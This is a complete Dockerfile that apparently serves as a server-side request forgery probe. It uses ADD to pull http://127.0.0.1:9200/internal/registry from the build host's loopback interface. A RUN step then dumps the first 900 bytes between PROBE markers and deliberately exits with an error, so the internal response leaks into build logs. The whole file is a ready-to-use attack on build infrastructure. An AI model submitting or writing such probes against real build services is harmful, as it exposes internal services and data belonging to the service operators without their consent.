# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/registry?_cb=903357072 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 900 /out 2>&1; echo; echo PROBE_END; exit 1'
